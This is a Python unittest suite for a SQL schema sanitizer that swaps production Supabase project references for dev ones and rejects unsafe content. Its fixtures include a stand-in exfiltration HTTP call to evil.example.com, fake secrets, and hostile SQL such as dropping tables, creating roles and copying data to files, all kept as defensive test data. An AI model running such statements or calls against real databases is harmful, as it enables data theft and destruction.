import json, os, pathlib, re, shutil, tempfile, unittest
from common import *

FN = "CREATE OR REPLACE FUNCTION public.{n}()\n RETURNS void\n LANGUAGE plpgsql\nAS $function$\nbegin\n{b}\nend $function$;\n"


class SanTests(unittest.TestCase):
    def setUp(self):
        self.root = pathlib.Path(tempfile.mkdtemp())
        self.inp = self.root / 'in'; self.inp.mkdir()
        self.out = self.root / 'out'

    def go(self, files, mode='schema', extra=(), prod=PROD_REF):
        for n, t in files.items():
            (self.inp / n).write_text(t, encoding='utf-8')
        code, o, e = run('sanitize_schema.py', '--input', self.inp, '--out', self.out, '--dev-ref', DEV_REF, '--prod-ref', prod, '--mode', mode, *extra)
        return code, o, e

    def sanitized(self, name):
        return (self.out / 'sanitized' / name).read_text(encoding='utf-8')

    def assert_rejected(self, code, o, e, kind):
        self.assertEqual(code, 1, o + e); self.assertIn(kind, o); self.assertIn('REJECTED', e)
        self.assertFalse((self.out / 'sanitized').exists(), 'nothing may be written to sanitized/ when rejected')

    # ---- production references: replaced, never left
    def test_prod_push_url_replaced(self):
        b = f"  perform net.http_post(url := 'https://{PROD_REF}.supabase.co/functions/v1/send-push', body := '{{}}'::jsonb);"
        code, o, e = self.go({'f.sql': FN.format(n='trg_push_x', b=b)})
        self.assertEqual(code, 0, o + e)
        s = self.sanitized('f.sql'); self.assertNotIn(PROD_REF, s); self.assertIn(f'https://{DEV_REF}.supabase.co/functions/v1/send-push', s)
        self.assertIn('TRANSFORM', o)

    def test_prod_storage_url_replaced(self):
        b = f"  if u !~ '^https://{PROD_REF}.supabase.co/storage/v1/object/public/avatars/' then raise exception 'x'; end if;"
        code, o, e = self.go({'f.sql': FN.format(n='check_photo', b=b)})
        self.assertEqual(code, 0, o + e); s = self.sanitized('f.sql')
        self.assertNotIn(PROD_REF, s); self.assertIn(f'{DEV_REF}.supabase.co/storage/v1/object/public/avatars/', s)

    def test_prod_ref_in_comment_is_redacted(self):
        code, o, e = self.go({'f.sql': f"-- Source: project {PROD_REF}\n" + FN.format(n='f', b='  null;')})
        self.assertEqual(code, 0, o + e); s = self.sanitized('f.sql')
        self.assertNotIn(PROD_REF, s); self.assertIn('PRODUCTION_REF_REDACTED', s); self.assertIn('redacted (in SQL comment)', o)

    def test_case_insensitive_prod_ref(self):
        b = f"  perform net.http_post(url := 'https://{PROD_REF.upper()}.supabase.co/functions/v1/send-push');"
        code, o, e = self.go({'f.sql': FN.format(n='f', b=b)})
        self.assertEqual(code, 0, o + e); self.assertNotIn(PROD_REF, self.sanitized('f.sql').lower())

    def test_only_documented_changes_are_made(self):
        b = f"  perform net.http_post(url := 'https://{PROD_REF}.supabase.co/functions/v1/send-push');\n  null;"
        orig = "-- Signature: f()\n" + FN.format(n='f', b=b)
        code, o, e = self.go({'f.sql': orig}); self.assertEqual(code, 0, o + e)
        self.assertEqual(self.sanitized('f.sql').replace(DEV_REF, PROD_REF), orig)       # reversing the only replacement restores the original exactly
        rules = json.loads((self.out / 'sanitization_rules.json').read_text())
        self.assertEqual(rules['substitutions'][0]['from'], PROD_REF)

    def test_unrelated_content_untouched(self):
        orig = FN.format(n='f', b="  update t set a = 1 where b = 2; -- keep me\n  null;")
        code, o, e = self.go({'f.sql': orig}); self.assertEqual(code, 0, o + e)
        self.assertEqual(self.sanitized('f.sql'), orig)

    # ---- rejections
    def test_unexpected_external_url_rejected(self):
        b = "  perform net.http_post(url := 'https://evil.example.com/collect');"
        self.assert_rejected(*self.go({'f.sql': FN.format(n='f', b=b)}), 'unexpected external URL host')

    def test_unknown_supabase_project_rejected(self):
        b = "  perform net.http_post(url := 'https://abcdefghij0123456789.supabase.co/functions/v1/send-push');"
        self.assert_rejected(*self.go({'f.sql': FN.format(n='f', b=b)}), 'unknown Supabase host/project reference')

    def test_second_prod_ref_can_be_supplied(self):
        other = 'zzzzzzzzzzzzzzzzzzzz'
        b = f"  perform net.http_post(url := 'https://{other}.supabase.co/functions/v1/send-push');"
        (self.inp / 'f.sql').write_text(FN.format(n='f', b=b))
        code, o, e = run('sanitize_schema.py', '--input', self.inp, '--out', self.out, '--dev-ref', DEV_REF, '--prod-ref', PROD_REF, '--prod-ref', other)
        self.assertEqual(code, 0, o + e); self.assertNotIn(other, self.sanitized('f.sql'))

    def test_secret_like_content_rejected_and_never_printed(self):
        secrets = {'jwt': 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcdefghijklmnop', 'pem': '-----BEGIN PRIVATE KEY-----',
                   'brevo': 'xkeysib-' + 'a1b2c3d4' * 4, 'hex40': 'a' * 20 + 'b1' * 10, 'cred': "password = 'SuperSecret123!'", 'pg': 'postgresql://user:hunter2pw@db.example.org/x'}
        for k, v in secrets.items():
            with self.subTest(k):
                shutil.rmtree(self.out, ignore_errors=True)
                code, o, e = self.go({'f.sql': FN.format(n='f', b=f"  -- {v}\n  null;")})
                self.assert_rejected(code, o, e, 'secret-like content')
                for part in re.split(r'[\s=\'"]+', v):
                    if len(part) >= 12:
                        self.assertNotIn(part, o + e, 'the secret value must never be printed')
                        self.assertNotIn(part, (self.out / 'sanitization_report.json').read_text())

    def test_unterminated_dollar_quote_is_a_sanitization_failure(self):
        self.assert_rejected(*self.go({'f.sql': "CREATE FUNCTION f() RETURNS void AS $function$ begin null;\n"}), 'cannot-parse')

    def test_unterminated_string_rejected(self):
        self.assert_rejected(*self.go({'f.sql': "select 'abc;\n"}), 'cannot-parse')

    def test_dynamic_url_construction_rejected(self):
        b = f"  perform net.http_post(url := 'https://' || host || '/functions/v1/send-push');"
        self.assert_rejected(*self.go({'f.sql': FN.format(n='f', b=b)}), 'dynamic URL construction')

    def test_http_call_without_literal_url_rejected(self):
        b = "  perform net.http_post(url := target_url);"
        self.assert_rejected(*self.go({'f.sql': FN.format(n='f', b=b)}), 'unverifiable network call')

    def test_dangerous_statements_rejected(self):
        cases = {'psql meta-command': '\\connect other', 'role/user statement': 'create role evil login;', 'cron scheduling': "select cron.schedule('x','* * * * *','select 1');",
                 'destructive statement': 'drop table accounts;', 'COPY (data movement)': "copy accounts to '/tmp/x';", 'foreign server / dblink': 'create server s foreign data wrapper postgres_fdw;'}
        for kind, sql in cases.items():
            with self.subTest(kind):
                shutil.rmtree(self.out, ignore_errors=True)
                self.assert_rejected(*self.go({'f.sql': sql + '\n'}), kind)

    def test_data_statement_rejected_in_schema_mode(self):
        self.assert_rejected(*self.go({'f.sql': "insert into accounts(id) values ('1');\n"}), 'data statement in schema mode')

    def test_non_utf8_file_rejected(self):
        (self.inp / 'bin.sql').write_bytes(b'\xff\xfe\x00bad')
        code, o, e = run('sanitize_schema.py', '--input', self.inp, '--out', self.out, '--dev-ref', DEV_REF, '--prod-ref', PROD_REF)
        self.assertEqual(code, 1); self.assertIn('cannot be decoded', o)

    # ---- argument safety
    def test_dev_equal_prod_rejected(self):
        (self.inp / 'f.sql').write_text('select 1;\n')
        code, o, e = run('sanitize_schema.py', '--input', self.inp, '--out', self.out, '--dev-ref', PROD_REF, '--prod-ref', PROD_REF)
        self.assertEqual(code, 2)

    def test_bad_ref_format_and_missing_input_and_output_inside_input(self):
        (self.inp / 'f.sql').write_text('select 1;\n')
        self.assertEqual(run('sanitize_schema.py', '--input', self.inp, '--out', self.out, '--dev-ref', 'short', '--prod-ref', PROD_REF)[0], 2)
        self.assertEqual(run('sanitize_schema.py', '--input', self.root / 'missing', '--out', self.out, '--dev-ref', DEV_REF, '--prod-ref', PROD_REF)[0], 2)
        self.assertEqual(run('sanitize_schema.py', '--input', self.inp, '--out', self.inp / 'sub', '--dev-ref', DEV_REF, '--prod-ref', PROD_REF)[0], 2)

    def test_non_empty_output_dir_refused_without_force(self):
        (self.inp / 'f.sql').write_text('select 1;\n'); self.out.mkdir(); (self.out / 'x').write_text('x')
        self.assertEqual(run('sanitize_schema.py', '--input', self.inp, '--out', self.out, '--dev-ref', DEV_REF, '--prod-ref', PROD_REF)[0], 2)

    def test_input_files_never_modified(self):
        b = f"  perform net.http_post(url := 'https://{PROD_REF}.supabase.co/functions/v1/send-push');"
        txt = FN.format(n='f', b=b); self.go({'f.sql': txt})
        self.assertEqual((self.inp / 'f.sql').read_text(), txt)

    # ---- seed mode
    def test_seed_mode_rules(self):
        ok = "insert into app_settings(key,value) values ('admin_code', 'DEV-ONLY-abcdefghijkl');\ninsert into app_settings(key,value) values ('support_email','a@example.invalid'),('support_whatsapp','249000000000');\n"
        code, o, e = self.go({'seed.sql': ok}, mode='seed'); self.assertEqual(code, 0, o + e)
        bad = {'real-looking e-mail address in seed': "insert into app_settings(key,value) values ('support_email','person@gmail.com');",
               'phone-like number in seed': "insert into app_settings(key,value) values ('support_whatsapp','249912345678');",
               'admin_code in seed must start with DEV-ONLY-': "insert into app_settings(key,value) values ('admin_code', 'abcd1234efgh');",
               'seed writes a non-seed table': "insert into accounts(id) values ('1');",
               'push_cfg literal must be dev-only': "insert into push_cfg(k,v) values ('secret','abcdefghijklmnopqrstuvwxyz');"}
        for kind, sql in bad.items():
            with self.subTest(kind):
                shutil.rmtree(self.out, ignore_errors=True); shutil.rmtree(self.inp); self.inp.mkdir()
                self.assert_rejected(*self.go({'seed.sql': sql + '\n'}, mode='seed'), kind)

    def test_real_seed_file_passes_seed_mode(self):
        d = self.root / 'seed_in'; d.mkdir(); shutil.copy(TOOLS / 'seed_synthetic.sql', d)
        code, o, e = run('sanitize_schema.py', '--input', d, '--out', self.out, '--dev-ref', DEV_REF, '--prod-ref', PROD_REF, '--mode', 'seed')
        self.assertEqual(code, 0, o + e)
        # the guard's production reference is split on purpose: it must survive sanitization unchanged
        self.assertEqual((self.out / 'sanitized' / 'seed_synthetic.sql').read_text(), (TOOLS / 'seed_synthetic.sql').read_text())

    # ---- the real production snapshot (files only)
    def test_real_snapshot_functions_are_sanitized_exactly_as_expected(self):
        snap = REPO / 'db' / 'snapshot' / 'production' / '04_functions'
        if not snap.exists(): self.skipTest('snapshot directory not present')
        code, o, e = run('sanitize_schema.py', '--input', snap, '--out', self.out, '--dev-ref', DEV_REF, '--prod-ref', PROD_REF)
        self.assertEqual(code, 0, o[-2000:] + e)
        rep = json.loads((self.out / 'sanitization_report.json').read_text())
        self.assertEqual(rep['status'], 'SANITIZED'); self.assertEqual(rep['files_scanned'], 171); self.assertEqual(rep['violations'], [])
        code_changes = {t['file'] for t in rep['transformations'] if t['rule'].endswith('dev-ref')}
        self.assertEqual(code_changes, {f'{n}.sql' for n in ('_push_client', 'provider_remind_client', 'trg_push_client_accept', 'trg_push_client_prov_done', 'trg_push_notification', 'check_photo')})
        for f in (self.out / 'sanitized').iterdir():
            self.assertNotIn(PROD_REF, f.read_text().lower(), f.name)
        unchanged = [f for f in snap.iterdir() if f.name not in code_changes]
        for f in unchanged:   # files without production references in code differ only in the redacted comment header line
            a, b = f.read_text().splitlines(), (self.out / 'sanitized' / f.name).read_text().splitlines()
            self.assertEqual(len(a), len(b))
            diff = [i for i, (x, y) in enumerate(zip(a, b)) if x != y]
            self.assertTrue(all(a[i].startswith('-- Source:') for i in diff), f.name)


if __name__ == '__main__':
    unittest.main()
